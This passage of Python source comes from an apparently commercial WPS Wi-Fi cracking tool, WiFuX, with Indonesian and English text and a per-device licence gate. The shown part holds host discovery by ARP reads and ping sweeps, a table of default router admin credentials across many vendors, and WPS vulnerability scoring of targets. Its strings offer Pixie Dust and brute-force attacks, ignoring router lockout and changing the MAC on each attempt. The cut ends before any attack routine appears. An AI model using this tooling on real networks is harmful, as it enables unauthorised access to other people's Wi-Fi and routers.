import sys
import atexit
import subprocess
import os
import tempfile
import shutil
import re
import codecs
import socket
import pathlib
import time
import json
import threading
from datetime import datetime
import collections
import statistics
import csv
from pathlib import Path
from typing import Dict
red = '\x1b[1;31m'
green = '\x1b[1;32m'
yellow = '\x1b[1;33m'
blue = '\x1b[1;34m'
magenta = '\x1b[1;35m'
cyan = '\x1b[1;36m'
light_gray = '\x1b[1;37m'
reset = '\x1b[0m'
white = '\x1b[1;97m'
ok = f'{green}[{white}+{green}]{reset}'
err = f'{red}[{white}-{red}]{reset}'
warn = f'{yellow}[{white}!{yellow}]{reset}'
info = f'{blue}[{white}*{blue}]{reset}'
ask = f'{cyan}[{white}?{cyan}]{reset}'
iinfo = f'{blue}[{white}i{blue}]{reset}'
p_ok = f'{green}[{white}P{green}]{reset}'
# Tema Premium: 30 warna aksen dari ~/.WiFuX/theme
_PREMIUM_THEMES = {
    'hijau': 46, 'emas': 220, 'ungu': 141, 'merah': 196, 'cyan': 51,
    'biru': 33, 'pink': 213, 'oranye': 208, 'kuning': 226, 'magenta': 201,
    'toska': 43, 'lime': 118, 'violet': 99, 'salmon': 209, 'turkis': 80,
    'lavender': 183, 'mint': 121, 'peach': 216, 'sky': 117, 'rose': 211,
    'amber': 214, 'jade': 35, 'indigo': 63, 'fuchsia': 165, 'coral': 203,
    'olive': 142, 'teal': 37, 'plum': 134, 'gold': 178, 'silver': 250,
}
try:
    _theme = (Path.home() / '.WiFuX' / 'theme').read_text(encoding='utf-8').strip()
except Exception:
    _theme = 'hijau'
if _theme in _PREMIUM_THEMES and _theme != 'hijau':
    _code = _PREMIUM_THEMES[_theme]
    green = f'\x1b[38;5;{_code}m'
    cyan = f'\x1b[38;5;{_code}m'
ok = f'{green}[{white}+{green}]{reset}'


# ── Bahasa / Language (id|en) ─────────────────
def _load_lang():
    env = os.environ.get('WIFUX_LANG', '').strip().lower()
    if env in ('id', 'en'):
        return env
    try:
        val = (pathlib.Path.home() / '.WiFuX' / 'lang').read_text(encoding='utf-8').strip().lower()
        if val in ('id', 'en'):
            return val
    except Exception:
        pass
    # Deteksi bahasa sistem perangkat (Android locale)
    try:
        import subprocess as _sp
        for _prop in ('persist.sys.locale', 'ro.product.locale', 'persist.sys.language'):
            _loc = _sp.run(['getprop', _prop], capture_output=True, text=True, timeout=3).stdout.strip().lower()
            if _loc:
                return 'id' if _loc.startswith(('id', 'in')) else 'en'
    except Exception:
        pass
    import locale as _locale
    _loc = (_locale.getdefaultlocale()[0] or '').lower()
    if _loc:
        return 'id' if _loc.startswith(('id', 'in')) else 'en'
    return 'id'

LANG = _load_lang()

def set_lang(lang):
    global LANG
    if lang in ('id', 'en'):
        LANG = lang
        os.environ['WIFUX_LANG'] = lang
        try:
            d = pathlib.Path.home() / '.WiFuX'
            d.mkdir(parents=True, exist_ok=True)
            (d / 'lang').write_text(lang + '\n', encoding='utf-8')
        except Exception:
            pass
    return LANG

def tr(id_text, en_text):
    return id_text if LANG == 'id' else en_text
import re as _re
def _valid_bssid(v):
    if not _re.fullmatch(r'([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}', v or ''):
        raise __import__('argparse').ArgumentTypeError(tr('Format BSSID tidak valid (AA:BB:CC:DD:EE:FF)', 'Invalid BSSID format (AA:BB:CC:DD:EE:FF)'))
    return v.upper()
def _valid_iface(v):
    if not _re.fullmatch(r'[A-Za-z0-9_.-]{1,16}', v or ''):
        raise __import__('argparse').ArgumentTypeError(tr('Nama interface tidak valid', 'Invalid interface name'))
    return v


# ── Fitur v3.5: lockout, profil, cek update, audit pasif ──
def _wifux_dir():
    d = pathlib.Path.home() / '.WiFuX'
    try:
        d.mkdir(parents=True, exist_ok=True)
    except Exception:
        pass
    return d

# ── Lisensi offline per perangkat / Offline per-device license (v3.5) ──
_LICENSE_N = 16517214480402052456674370263535900255504924749837358809032606960990818281875688553083229960173317921911137155235138822404317448089352799649056081094020578226317981886410982110154688415861338778829749905988936340587261206731732252276401323877797658104364337898271640470743090124890471456180672531261441313642573662127148739414600536954837209200573705773046252105399113833168234631307740500815713514668100135263884517460384631572893100935772864240391321876003698335267155473473729978595464234727855630239473688020525502274969711069053071566995927372075585935705864443937123928671947097587972383932892110122904795756327
_LICENSE_E = 65537
def _device_id():
    raw = ''
    try:
        out = subprocess.run(['settings', 'get', 'secure', 'android_id'], capture_output=True, text=True, timeout=5).stdout.strip()
        if out and out.lower() not in ('null', 'unknown'):
            raw = 'android:' + out
    except Exception:
        pass
    if not raw:
        try:
            raw = 'machine:' + pathlib.Path('/etc/machine-id').read_text(encoding='utf-8').strip()
        except Exception:
            raw = ''
    if not raw or raw.endswith(':'):
        import uuid as _uuid
        raw = 'host:' + socket.gethostname() + ':' + format(_uuid.getnode(), '012x')
    import hashlib as _hashlib, base64 as _base64
    digest = _hashlib.sha256(('WiFuX|' + raw).encode()).digest()
    code = _base64.b32encode(digest[:9]).decode().rstrip('=')
    return 'WFX-' + '-'.join(code[i:i+4] for i in range(0, 12, 4))
def _license_valid(key, device_id):
    try:
        import base64 as _base64, hashlib as _hashlib
        clean = ''.join((key or '').split()).replace('-', '').upper()
        sig = _base64.b32decode(clean + '=' * ((8 - len(clean) % 8) % 8))
        if len(sig) != 256:
            return False
        m = pow(int.from_bytes(sig, 'big'), _LICENSE_E, _LICENSE_N).to_bytes(256, 'big')
        digest_info = bytes.fromhex('3031300d060960864801650304020105000420') + _hashlib.sha256(('WiFuX-LICENSE|' + device_id).encode()).digest()
        return m[:2] == b'\x00\x01' and m.endswith(digest_info) and set(m[2:-len(digest_info)-1]) == {255} and m[-len(digest_info)-1] == 0
    except Exception:
        return False
def _license_info(key, device_id):
    """Kembalikan dict {owner, expiry} bila kunci valid & belum kedaluwarsa, else None.
    Format lama: tanda tangan device saja (selamanya). Format v2: SIG.PAYLOAD
    PAYLOAD base32 dari 'device|expiryYYYY-MM-DD/FOREVER|owner'."""
    try:
        import base64 as _b64, hashlib as _h, datetime as _dt
        key = (key or '').strip()
        if '.' in key:
            sig_part, payload_part = key.rsplit('.', 1)
            clean = ''.join(payload_part.split()).replace('-', '').upper()
            payload = _b64.b32decode(clean + '=' * ((8 - len(clean) % 8) % 8)).decode('utf-8')
            dev, expiry, owner = (payload.split('|', 2) + ['', ''])[:3]
            if dev != device_id:
                return None
            if expiry != 'FOREVER':
                if _dt.date.today() > _dt.date.fromisoformat(expiry):
                    return None
            msg = 'WiFuX-LICENSE2|' + payload
            info = {'owner': owner, 'expiry': expiry}
        else:
            sig_part = key
            msg = 'WiFuX-LICENSE|' + device_id
            info = {'owner': '', 'expiry': 'FOREVER'}
        clean = ''.join(sig_part.split()).replace('-', '').upper()
        sig = _b64.b32decode(clean + '=' * ((8 - len(clean) % 8) % 8))
        if len(sig) != 256:
            return None
        m = pow(int.from_bytes(sig, 'big'), _LICENSE_E, _LICENSE_N).to_bytes(256, 'big')
        digest_info = bytes.fromhex('3031300d060960864801650304020105000420') + _h.sha256(msg.encode()).digest()
        if m[:2] == b'\x00\x01' and m.endswith(digest_info) and set(m[2:-len(digest_info)-1]) == {255} and m[-len(digest_info)-1] == 0:
            return info
        return None
    except Exception:
        return None
def _saved_license_info():
    try:
        saved = (_wifux_dir() / 'license').read_text(encoding='utf-8').strip()
    except Exception:
        return None
    return _license_info(saved, _device_id()) if saved else None
def _require_license():
    device_id = _device_id()
    lic_path = _wifux_dir() / 'license'
    try:
        saved = lic_path.read_text(encoding='utf-8').strip()
    except Exception:
        saved = ''
    if saved and _license_info(saved, device_id):
        return True
    import subprocess as _sp, urllib.parse as _up
    def _open_contact(url):
        cmds = []
        try:
            if os.getuid() == 0:
                cmds.append(['su', '-c', f'am start --user 0 -a android.intent.action.VIEW -d "{url}"'])
        except Exception:
            pass
        cmds += [['termux-open-url', url], ['xdg-open', url]]
        for cmd in cmds:
            try:
                if _sp.run(cmd, stdout=_sp.DEVNULL, stderr=_sp.DEVNULL, timeout=10).returncode == 0:
                    return
            except Exception:
                continue
        print(url)
    while True:
        print(f'{yellow}🔐 ' + tr('WiFuX Premium memerlukan kunci izin dari GsmXteaM.', 'WiFuX Premium requires a permission key from GsmXteaM.') + reset)
        print(f'{cyan}' + tr('ID perangkat Anda:', 'Your device ID:') + f'{reset} {green}{device_id}{reset}')
        print(f'{white}' + tr('Minta kunci izin dengan mengirim ID perangkat ke:', 'Request a permission key by sending your device ID to:') + reset)
        print(f'  {green}[1]{reset} {green}WhatsApp{reset}')
        print(f'  {cyan}[2]{reset} {cyan}Telegram{reset}')
        print(f'  {yellow}[3]{reset} {yellow}' + tr('Masukkan kunci izin', 'Enter permission key') + reset)
        print(f'  {red}[0]{reset} {red}' + tr('Keluar', 'Exit') + reset)
        try:
            choice = input(f'{cyan}' + tr('Pilih menu: ', 'Select option: ') + reset).strip()
        except (KeyboardInterrupt, EOFError):
            print()
            return False
        if choice == '1':
            _open_contact('https://wa.me/6285926412675?text=' + _up.quote(tr('Halo GsmXteaM, saya minta kunci izin WiFuX. ID perangkat: ', 'Hello GsmXteaM, I request a WiFuX permission key. Device ID: ') + device_id))
            continue
        if choice == '2':
            _open_contact('https://t.me/crv9x')
            continue
        if choice in ('0', 'q', ''):
            return False
        if choice != '3':
            continue
        try:
            key = input(tr('Masukkan kunci izin (kosong untuk keluar): ', 'Enter permission key (empty to exit): ')).strip()
        except (KeyboardInterrupt, EOFError):
            print()
            return False
        if not key:
            return False
        if not _license_info(key, device_id):
            print(tr('Kunci izin tidak valid untuk perangkat ini.', 'Permission key is not valid for this device.'))
            continue
        break
    try:
        lic_path.write_text(key + '\n', encoding='utf-8')
    except Exception:
        pass
    print(tr('Kunci izin diterima. Status: Premium. Selamat menggunakan WiFuX!', 'Permission key accepted. Status: Premium. Enjoy WiFuX!'))
    return True


def _load_json_file(path, default):
    try:
        data = json.loads(pathlib.Path(path).read_text(encoding='utf-8'))
        return data if isinstance(data, type(default)) else default
    except Exception:
        return default

def _save_json_file(path, data):
    try:
        p = pathlib.Path(path)
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(json.dumps(data, indent=2, ensure_ascii=False), encoding='utf-8')
        return True
    except Exception:
        return False

def lockout_count(bssid):
    data = _load_json_file(_wifux_dir() / 'lockout.json', {})
    entry = data.get((bssid or '').upper(), {})
    return int(entry.get('count', 0)) if isinstance(entry, dict) else 0

def record_nack(bssid):
    """Hitung WSC NACK per BSSID; peringatkan mulai NACK ke-3 (lockout)."""
    if not bssid:
        return 0
    bssid = bssid.upper()
    path = _wifux_dir() / 'lockout.json'
    data = _load_json_file(path, {})
    entry = data.get(bssid, {}) if isinstance(data.get(bssid), dict) else {}
    count = int(entry.get('count', 0)) + 1
    data[bssid] = {'count': count, 'last': datetime.now().isoformat()}
    _save_json_file(path, data)
    if count >= 3:
        print(f"{warn} " + tr(
            f'WSC NACK ke-{count} untuk {bssid} — router kemungkinan lockout. Berhenti, reboot router, lalu coba sekali saja.',
            f'WSC NACK #{count} for {bssid} — router is likely locked out. Stop, reboot the router, then try once.'))
    return count

def clear_lockout(bssid):
    if not bssid:
        return
    path = _wifux_dir() / 'lockout.json'
    data = _load_json_file(path, {})
    if data.pop(bssid.upper(), None) is not None:
        _save_json_file(path, data)

def load_profiles():
    data = _load_json_file(_wifux_dir() / 'profiles.json', [])
    return [p for p in data if isinstance(p, dict) and p.get('bssid')]

def save_profiles(profiles):
    return _save_json_file(_wifux_dir() / 'profiles.json', profiles)

def add_profile(label, bssid, mode, pin=''):
    profiles = load_profiles()
    profile = {'label': label or bssid.upper(), 'bssid': bssid.upper(),
               'mode': mode, 'pin': pin or '', 'created': datetime.now().isoformat()}
    profiles.append(profile)
    save_profiles(profiles)
    return profile

def delete_profile(index):
    profiles = load_profiles()
    if 0 <= index < len(profiles):
        removed = profiles.pop(index)
        save_profiles(profiles)
        return removed
    return None

OUI_VENDOR = {
    # TP-Link
    "50C7BF": "TP-Link", "60E327": "TP-Link", "84D81B": "TP-Link",
    "B04E26": "TP-Link", "C025A5": "TP-Link", "EC086B": "TP-Link",
    "F4F26D": "TP-Link",
    # Xiaomi
    "0C1DAF": "Xiaomi", "14F65A": "Xiaomi", "286C07": "Xiaomi",
    "3480B3": "Xiaomi", "64CC2E": "Xiaomi", "7C1DD8": "Xiaomi",
    "8CBEBE": "Xiaomi", "ACC1EE": "Xiaomi", "F0B429": "Xiaomi",
    "009EC8": "Xiaomi", "ECD09F": "Xiaomi",
    # ZTE
    "301F48": "ZTE",
    # Samsung
    "0012FB": "Samsung", "001B98": "Samsung", "002399": "Samsung",
    "34BE00": "Samsung", "78521A": "Samsung", "8425DB": "Samsung",
    "90187C": "Samsung", "A0CBCC": "Samsung", "BC4486": "Samsung",
    "D022BE": "Samsung", "E440E2": "Samsung", "F025B7": "Samsung",
    # Apple
    "000393": "Apple", "001124": "Apple", "0017F2": "Apple",
    "001FF3": "Apple", "002312": "Apple", "0026BB": "Apple",
    "283737": "Apple", "3C0754": "Apple",
    # Huawei
    "001882": "Huawei", "001E10": "Huawei", "002568": "Huawei",
    "00259E": "Huawei", "0034FE": "Huawei", "00464B": "Huawei",
    "005A13": "Huawei", "00664B": "Huawei", "006883": "Huawei",
    "009ACD": "Huawei",
    # Espressif (ESP32 / ESP8266 — IoT)
    "240AC4": "Espressif", "246F28": "Espressif", "30AEA4": "Espressif",
    "3C71BF": "Espressif", "84F3EB": "Espressif", "A47B9D": "Espressif",
    "AC6706": "Espressif", "BCDDC2": "Espressif", "DC4F22": "Espressif",
    # Raspberry Pi
    "B827EB": "Raspberry Pi", "D83ADD": "Raspberry Pi",
    "DCA632": "Raspberry Pi", "E45F01": "Raspberry Pi",
    # D-Link
    "000500": "D-Link", "001346": "D-Link", "0015E9": "D-Link",
    "00179A": "D-Link", "00195B": "D-Link", "001B11": "D-Link",
    "001E58": "D-Link", "002191": "D-Link",
    # MikroTik
    "000C42": "MikroTik", "085531": "MikroTik", "18FD74": "MikroTik",
    "2CC81B": "MikroTik", "488F5A": "MikroTik", "4C5E0C": "MikroTik",
    "6C3B6B": "MikroTik", "744D28": "MikroTik", "B869F4": "MikroTik",
    "CC2DE0": "MikroTik", "D4CA6D": "MikroTik", "E48D8C": "MikroTik",
    # Netgear
    "00095B": "Netgear", "000FB5": "Netgear", "00146C": "Netgear",
    "00184D": "Netgear", "001B2F": "Netgear", "001E2A": "Netgear",
    "001F33": "Netgear", "00223F": "Netgear",
    # Asus
    "000C6E": "Asus", "000EA6": "Asus", "00112F": "Asus",
    "0013D4": "Asus", "0015F2": "Asus", "001731": "Asus",
    "0018F3": "Asus", "0019D1": "Asus", "001A92": "Asus",
    "001BFC": "Asus",
    # Intel
    "0002B3": "Intel", "000347": "Intel", "000423": "Intel",
    "0007E9": "Intel", "000CF1": "Intel", "000E0C": "Intel",
    "000F1F": "Intel", "001111": "Intel", "0012F0": "Intel",
    # Ubiquiti
    "00156D": "Ubiquiti", "002722": "Ubiquiti", "0418D6": "Ubiquiti",
    "18E829": "Ubiquiti", "24A43C": "Ubiquiti", "687251": "Ubiquiti",
    "7483C2": "Ubiquiti", "788A20": "Ubiquiti", "802AA8": "Ubiquiti",
    "B4FBE4": "Ubiquiti", "DC9FDB": "Ubiquiti", "E063DA": "Ubiquiti",
    # Google / Amazon
    "001A11": "Google", "3C5AB4": "Google",
    "6837E9": "Amazon", "74C63B": "Amazon", "F0272D": "Amazon",
    # Tenda
    "C83A35": "Tenda", "D83214": "Tenda",
    # Realtek
    "00E04C": "Realtek",
}


def _cmd_out(args, timeout=8):
    try:
        return subprocess.run(args, capture_output=True, text=True, timeout=timeout).stdout
    except Exception:
        return ''
def _root_cmd_out(args, timeout=8):
    return _cmd_out(['su', '-c', ' '.join(args)], timeout)
def _valid_ip(ip):
    parts = str(ip).split('.')
    return len(parts) == 4 and all(p.isdigit() and 0 <= int(p) <= 255 for p in parts)
def _vendor_lookup(mac):
    import re as _re
    clean = _re.sub(r'[^0-9A-Fa-f]', '', mac or '').upper()
    if len(clean) != 12:
        return '-', '-'
    if clean[1] in '26AE':
        return tr('MAC acak', 'Random MAC'), 'acak'
    return OUI_VENDOR.get(clean[:6], tr('Tidak dikenal', 'Unknown')), 'offline'
_ARP_STATE_MATI = {'FAILED', 'INCOMPLETE', 'PROBE'}
def _parse_arp_text(text):
    import re as _re
    table = {}
    for line in (text or '').splitlines():
        parts = line.split()
        if not parts:
            continue
        if 'lladdr' in parts:
            try:
                ip = parts[0]; mac = parts[parts.index('lladdr') + 1]
            except (IndexError, ValueError):
                continue
            if parts[-1].upper() in _ARP_STATE_MATI:
                continue
        elif len(parts) >= 4 and parts[0].count('.') == 3:
            try:
                if not int(parts[2], 16) & 0x2:
                    continue
            except ValueError:
                continue
            ip, mac = parts[0], parts[3]
        else:
            continue
        if _valid_ip(ip) and mac.lower() != '00:00:00:00:00:00' and _re.fullmatch(r'([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}', mac or ''):
            table.setdefault(ip, mac.lower())
    return table
def _read_arp_table():
    table = {}
    texts = [_cmd_out(['ip', 'neigh', 'show']), _root_cmd_out(['ip', 'neigh', 'show']), _root_cmd_out(['cat', '/proc/net/arp'])]
    try:
        texts.append(Path('/proc/net/arp').read_text(encoding='utf-8'))
    except Exception:
        pass
    for text in texts:
        if text:
            table.update(_parse_arp_text(text))
    return table
def _ping_host(ip, timeout=1.0):
    import shutil as _sh
    if not _sh.which('ping'):
        return False
    try:
        return subprocess.run(['ping', '-c', '1', '-W', str(int(timeout)), ip], capture_output=True, text=True, timeout=int(timeout) + 2).returncode == 0
    except Exception:
        return False
def _ping_sweep(hosts, workers=50):
    from concurrent.futures import ThreadPoolExecutor, as_completed
    import ipaddress as _ipa
    live, done, total = [], 0, len(hosts)
    with ThreadPoolExecutor(max_workers=workers) as pool:
        futures = {pool.submit(_ping_host, ip): ip for ip in hosts}
        for future in as_completed(futures):
            done += 1
            if done % 25 == 0 or done == total:
                print(f"\r[*] Progress: {done}/{total} " + tr('host di-ping...', 'hosts pinged...'), end='', flush=True)
            try:
                if future.result():
                    live.append(futures[future])
            except Exception:
                continue
    print()
    return sorted(live, key=lambda ip: int(_ipa.ip_address(ip)))

def _local_mac(interface='wlan0'):
    import re as _re
    for text in (_root_cmd_out(['ip', 'link', 'show', 'dev', interface]), _cmd_out(['ip', 'link', 'show', 'dev', interface])):
        m = _re.search(r'link/ether\s+([0-9A-Fa-f:]{17})', text or '')
        if m:
            return m.group(1).lower()
    return '-'

def _subnet_info():
    import ipaddress as _ipa, re as _re
    gateway = local_ip = ''
    out = _cmd_out(['ip', 'route']) + _root_cmd_out(['ip', 'route']) + _cmd_out(['ip', 'route', 'show', 'table', 'all']) + _root_cmd_out(['ip', 'route', 'show', 'table', 'all'])
    for line in out.splitlines():
        parts = line.split()
        if parts[:1] == ['default'] and 'via' in parts:
            gateway = parts[parts.index('via') + 1]
            if 'src' in parts:
                local_ip = parts[parts.index('src') + 1]
            break
    if not local_ip:
        out = _cmd_out(['ip', '-4', 'addr', 'show', 'wlan0']) or _root_cmd_out(['ip', '-4', 'addr', 'show', 'wlan0'])
        m = _re.search(r'inet (\d+\.\d+\.\d+\.\d+)', out or '')
        if m:
            local_ip = m.group(1)
    if not gateway:
        for prop in ('dhcp.wlan0.gateway', 'net.gateway'):
            val = _cmd_out(['getprop', prop]).strip()
            if _valid_ip(val):
                gateway = val
                break
    network = None
    for cand in (local_ip, gateway):
        if cand:
            try:
                network = _ipa.ip_network(f'{cand}/24', strict=False)
                break
            except ValueError:
                pass
    return {'gateway': gateway, 'local_ip': local_ip, 'network': str(network) if network else '-', 'network_obj': network}


DEFAULT_ROUTER_CREDS = {
    'ZTE': [('admin', 'admin'), ('user', 'user'), ('admin', 'zte'), ('support', 'support')],
    'Huawei': [('admin', 'admin'), ('root', 'admin'), ('telecomadmin', 'admintelecom')],
    'TP-Link': [('admin', 'admin'), ('admin', '1234')],
    'D-Link': [('admin', ''), ('admin', 'admin')],
    'Netgear': [('admin', 'password'), ('admin', '1234'), ('admin', 'admin')],
    'Asus': [('admin', 'admin')],
    'Xiaomi': [('admin', 'admin'), ('admin', 'password')],
    'Tenda': [('admin', 'admin')],
    'Totolink': [('admin', 'admin')],
    'Mercusys': [('admin', 'admin')],
    'Fiberhome': [('admin', 'admin'), ('user', 'user')],
    'Nokia': [('admin', 'admin')],
    'Alcatel': [('admin', 'admin')],
    'Linksys': [('admin', 'admin')],
    'Belkin': [('admin', ''), ('admin', 'admin')],
    'Buffalo': [('root', ''), ('admin', 'password')],
    'MikroTik': [('admin', '')],
    'Ubiquiti': [('ubnt', 'ubnt')],
    'Cisco': [('admin', 'admin'), ('cisco', 'cisco')],
    'Arris': [('admin', 'password'), ('admin', 'admin')],
    'Technicolor': [('admin', 'admin')],
    'Sagemcom': [('admin', 'admin')],
    'Edimax': [('admin', '1234')],
    'Zyxel': [('admin', '1234'), ('admin', 'admin')],
    'DrayTek': [('admin', 'admin')],
    'Trendnet': [('admin', 'admin')],
    'Hikvision': [('admin', '12345')],
    'Dahua': [('admin', 'admin')],
}

def _check_update_notice():
    """Cek update Premium segera setiap menu dibuka; diam saja kalau offline/gagal."""
    if os.environ.get('WIFUX_NO_UPDATE_CHECK'):
        return None
    script_dir = os.path.dirname(os.path.abspath(sys.argv[0])) or '.'
    local = remote = ''
    for cand in (script_dir, os.getcwd(), str(Path.home() / 'WiFuX')):
        try:
            local = subprocess.run(['git', '-c', 'safe.directory=*', '-C', cand, 'rev-parse', 'HEAD'],
                                   capture_output=True, text=True, timeout=5).stdout.strip()
            if local:
                break
        except Exception:
            continue
    try:
        out = subprocess.run(['git', 'ls-remote', 'https://github.com/GsmXteaM77/WiFuX.git', 'HEAD'],
                             capture_output=True, text=True, timeout=8).stdout.strip()
        remote = out.split()[0] if out else ''
    except Exception:
        pass
    if not remote:
        try:
            import urllib.request as _ur, json as _json
            req = _ur.Request('https://api.github.com/repos/GsmXteaM77/WiFuX/commits/main',
                              headers={'User-Agent': 'WiFuX-Premium'})
            with _ur.urlopen(req, timeout=8) as resp:
                remote = _json.loads(resp.read().decode('utf-8')).get('sha', '')
        except Exception:
            pass
    if remote and local and remote != local:
        return tr('★ Premium: update WiFuX tersedia lebih dulu — jalankan: wifux update',
                  '★ Premium: WiFuX update available early — run: wifux update')
    # Cadangan: commit lokal tidak terbaca (root/git) -> bandingkan dengan sha terakhir terlihat
    if remote and not local:
        seen_file = _wifux_dir() / 'last_remote_sha'
        try:
            seen = seen_file.read_text(encoding='utf-8').strip()
        except Exception:
            seen = ''
        try:
            seen_file.write_text(remote + '\n', encoding='utf-8')
        except Exception:
            pass
        if seen and seen != remote:
            return tr('★ Premium: update WiFuX tersedia lebih dulu — jalankan: wifux update',
                      '★ Premium: WiFuX update available early — run: wifux update')
    return None

def passive_score(network, vuln_entries=()):
    """Skor kerentanan WPS 0-100 dari data scan saja (tanpa serangan)."""
    if not network.get('WPS'):
        return 0, tr('Rendah', 'Low')
    score = 30
    if network.get('WPS locked'):
        score = 10
    else:
        score += 20
    level = network.get('vuln_level', 'non')
    score += {'strong_chance': 35, 'worth_a_try': 22, 'low_chance': 10}.get(level, 0)
    hay = ' '.join(str(network.get(k, '')) for k in ('Model', 'Device name', 'ESSID')).lower()
    prefix = str(network.get('BSSID', '')).replace(':', '').upper()[:6]
    for entry in vuln_entries:
        e = str(entry).strip().lower()
        if e and not e.startswith('#') and (e in hay or e.upper() == prefix):
            score += 15
            break
    try:
        signal = int(network.get('Level', -100))
    except Exception:
        signal = -100
    if signal >= -60:
        score += 10
    elif signal >= -75:
        score += 5
    score = max(0, min(100, score))
    label = tr('Tinggi', 'High') if score >= 70 else tr('Sedang', 'Medium') if score >= 40 else tr('Rendah', 'Low')
    return score, label

_PHRASES = [
    ('No WPS networks found!', 'Tidak ada jaringan WPS ditemukan!'),
    ('Turn on your hotspot if turned off!', 'Nyalakan hotspot jika mati!'),
    ('Turn on wifi for some moment then turn off!', 'Nyalakan WiFi sebentar lalu matikan!'),
    ('Turn off location if turned on!', 'Matikan lokasi jika menyala!'),
    ('Restarting in', 'Memulai ulang dalam'), ('second!', 'detik!'),
    ('Invalid number', 'Nomor tidak valid'),
    ('Run it as root', 'Jalankan sebagai root'),
    ('Unable to up interface', 'Tidak bisa mengaktifkan interface'),
    ('WiFi is rfkill blocked — attempting to unblock…', 'WiFi terblokir rfkill — mencoba membuka blokir…'),
    ('Running wpa_supplicant…', 'Menjalankan wpa_supplicant…'),
    ('Running Pixiewps…', 'Menjalankan Pixiewps…'),
    ('Scanning…', 'Memindai…'), ('Authenticating…', 'Autentikasi…'), ('Authenticated', 'Terautentikasi'),
    ('Associating with AP…', 'Menghubungkan ke AP…'), ('Associated with', 'Terhubung ke'),
    ('Sending EAPOL Start…', 'Mengirim EAPOL Start…'),
    ('Received Identity Request', 'Menerima Identity Request'),
    ('Sending Identity Response…', 'Mengirim Identity Response…'),
    ('Selected AP:', 'AP terpilih:'),
    ('Sending WPS Message', 'Mengirim Pesan WPS'), ('Received WPS Message', 'Menerima Pesan WPS'),
    ('Received WSC NACK', 'Menerima WSC NACK'), ('Error: wrong PIN code', 'Error: kode PIN salah'),
    ('The first half of the PIN is valid', 'Separuh pertama PIN valid'),
    ('length, skipping', 'panjang tidak valid, dilewati'), ('Invalid', 'Tidak valid'),
    ('Credentials saved to', 'Kredensial disimpan ke'),
    ('This network was already cracked!', 'Jaringan ini sudah pernah terbuka!'),
    ('No saved bruteforce sessions found.', 'Tidak ada sesi bruteforce tersimpan.'),
    ('Saved Sessions', 'Sesi Tersimpan'), ('Attempts', 'Percobaan'), ('Saved at', 'Disimpan pada'),
    ('Resume with:', 'Lanjutkan dengan:'), ('session(s) in', 'sesi di'),
    ('No cracked networks found in storage', 'Tidak ada jaringan terbuka di penyimpanan'),
    ('Cracked Networks', 'Jaringan Terbuka'), ('total):', 'total):'),
    ('Router Database', 'Database Router'), ('vendors in database', 'vendor di database'), ('models)', 'model)'),
    ('Weak Algorithm Detection', 'Deteksi Algoritma Lemah'),
    ('No weak-algorithm vendors detected in current scan.', 'Tidak ada vendor algoritma lemah terdeteksi di scan ini.'),
    ('PIXIE DUST VULNERABLE ROUTERS — WiFuX DATABASE', 'ROUTER RENTAN PIXIE DUST — DATABASE WiFuX'),
    ('Total Pixie Dust vulnerable vendors:', 'Total vendor rentan Pixie Dust:'),
    ('Failed to load vuln list:', 'Gagal memuat daftar rentan:'),
    ('Error saving data:', 'Error menyimpan data:'),
    ('Error while retrieving scan state:', 'Error mengambil status scan:'),
    ('Android: disabling Wi-Fi', 'Android: mematikan Wi-Fi'), ('Android: enabling Wi-Fi', 'Android: menyalakan Wi-Fi'),
    ('Error while disabling Wi-Fi:', 'Error mematikan Wi-Fi:'), ('Error while enabling Wi-Fi:', 'Error menyalakan Wi-Fi:'),
    ('Saved', 'Tersimpan'), ('Progress :', 'Progres :'), ('Speed :', 'Kecepatan :'), ('ETA :', 'Perkiraan :'),
    ('Starting WPS push button connection', 'Memulai koneksi tombol WPS'),
    ('PINs generated for', 'PIN dibuat untuk'), ('The only probable PIN is selected:', 'PIN yang paling mungkin dipilih:'),
    ('Quick Command Reference', 'Referensi Perintah Cepat'),
    ('WiFi interface name (required)', 'Nama interface WiFi (wajib)'),
    ('Target router MAC address', 'Alamat MAC router target'),
    ('Pixie Dust attack (fast, try first)', 'Serangan Pixie Dust (cepat, coba dulu)'),
    ('Bruteforce attack (slow, tries all)', 'Serangan Bruteforce (lambat, coba semua)'),
    ('Try a specific PIN manually', 'Coba PIN tertentu manual'),
    ('Pixie Dust full range (stronger)', 'Pixie Dust rentang penuh (lebih kuat)'),
    ('Delay between attempts (avoid lock)', 'Jeda antar percobaan (hindari kunci)'),
    ('WPS response timeout [default: 10s]', 'Timeout respons WPS [bawaan: 10s]'),
    ('Max attempts [0 = unlimited]', 'Maks percobaan [0 = tanpa batas]'),
    ('Ignore router lock, keep going', 'Abaikan kunci router, lanjut terus'),
    ('Change MAC on each attempt', 'Ganti MAC tiap percobaan'),
    ('Loop — restart scan after finishing', 'Loop — ulangi scan setelah selesai'),
    ('Verbose — show detailed output', 'Verbose — tampilkan output detail'),
    ('Push Button Connect (WPS button)', 'Push Button Connect (tombol WPS)'),
    ("Don't touch Android WiFi settings", 'Jangan ubah pengaturan WiFi Android'),
    ('Auto-unblock WiFi if rfkill blocked', 'Buka blokir WiFi otomatis jika rfkill'),
    ('Continue previous bruteforce session', 'Lanjutkan sesi bruteforce sebelumnya'),
    ('Show all saved sessions', 'Tampilkan semua sesi tersimpan'),
    ('Show Pixie Dust vulnerable routers', 'Tampilkan router rentan Pixie Dust'),
    ('Save cracked results as HTML report', 'Simpan hasil sebagai laporan HTML'),
    ('Default interface name (may vary)', 'Nama interface bawaan (bisa beda)'),
    ('Example:', 'Contoh:'), ('Full guide:', 'Panduan lengkap:'),
    ('Goodbye!', 'Sampai jumpa!'),
    ('WiFuX Report', 'Laporan WiFuX'), ('Generated:', 'Dibuat:'), ('Generated :', 'Dibuat :'),
    ('Networks Cracked', 'Jaringan Terbuka'), ('Networks  :', 'Jaringan  :'),
    ('<th>Date</th>', '<th>Tanggal</th>'), ('Date    :', 'Tanggal :'),
    ('Source  :', 'Sumber  :'), ('Signal  :', 'Sinyal  :'), ('Channel :', 'Kanal   :'),
    ('report saved:', 'laporan disimpan:'), ('report error:', 'error laporan:'),
    ('No cracked networks to report', 'Tidak ada jaringan terbuka untuk dilaporkan'),
    ('Report error:', 'Error laporan:'), ('Vulnerability Report', 'Laporan Kerentanan'),
    ('Signal Analysis Report', 'Laporan Analisis Sinyal'),
    ('Exit the script (otherwise continue to AP scan)?', 'Keluar dari script (atau lanjut scan AP)?'),
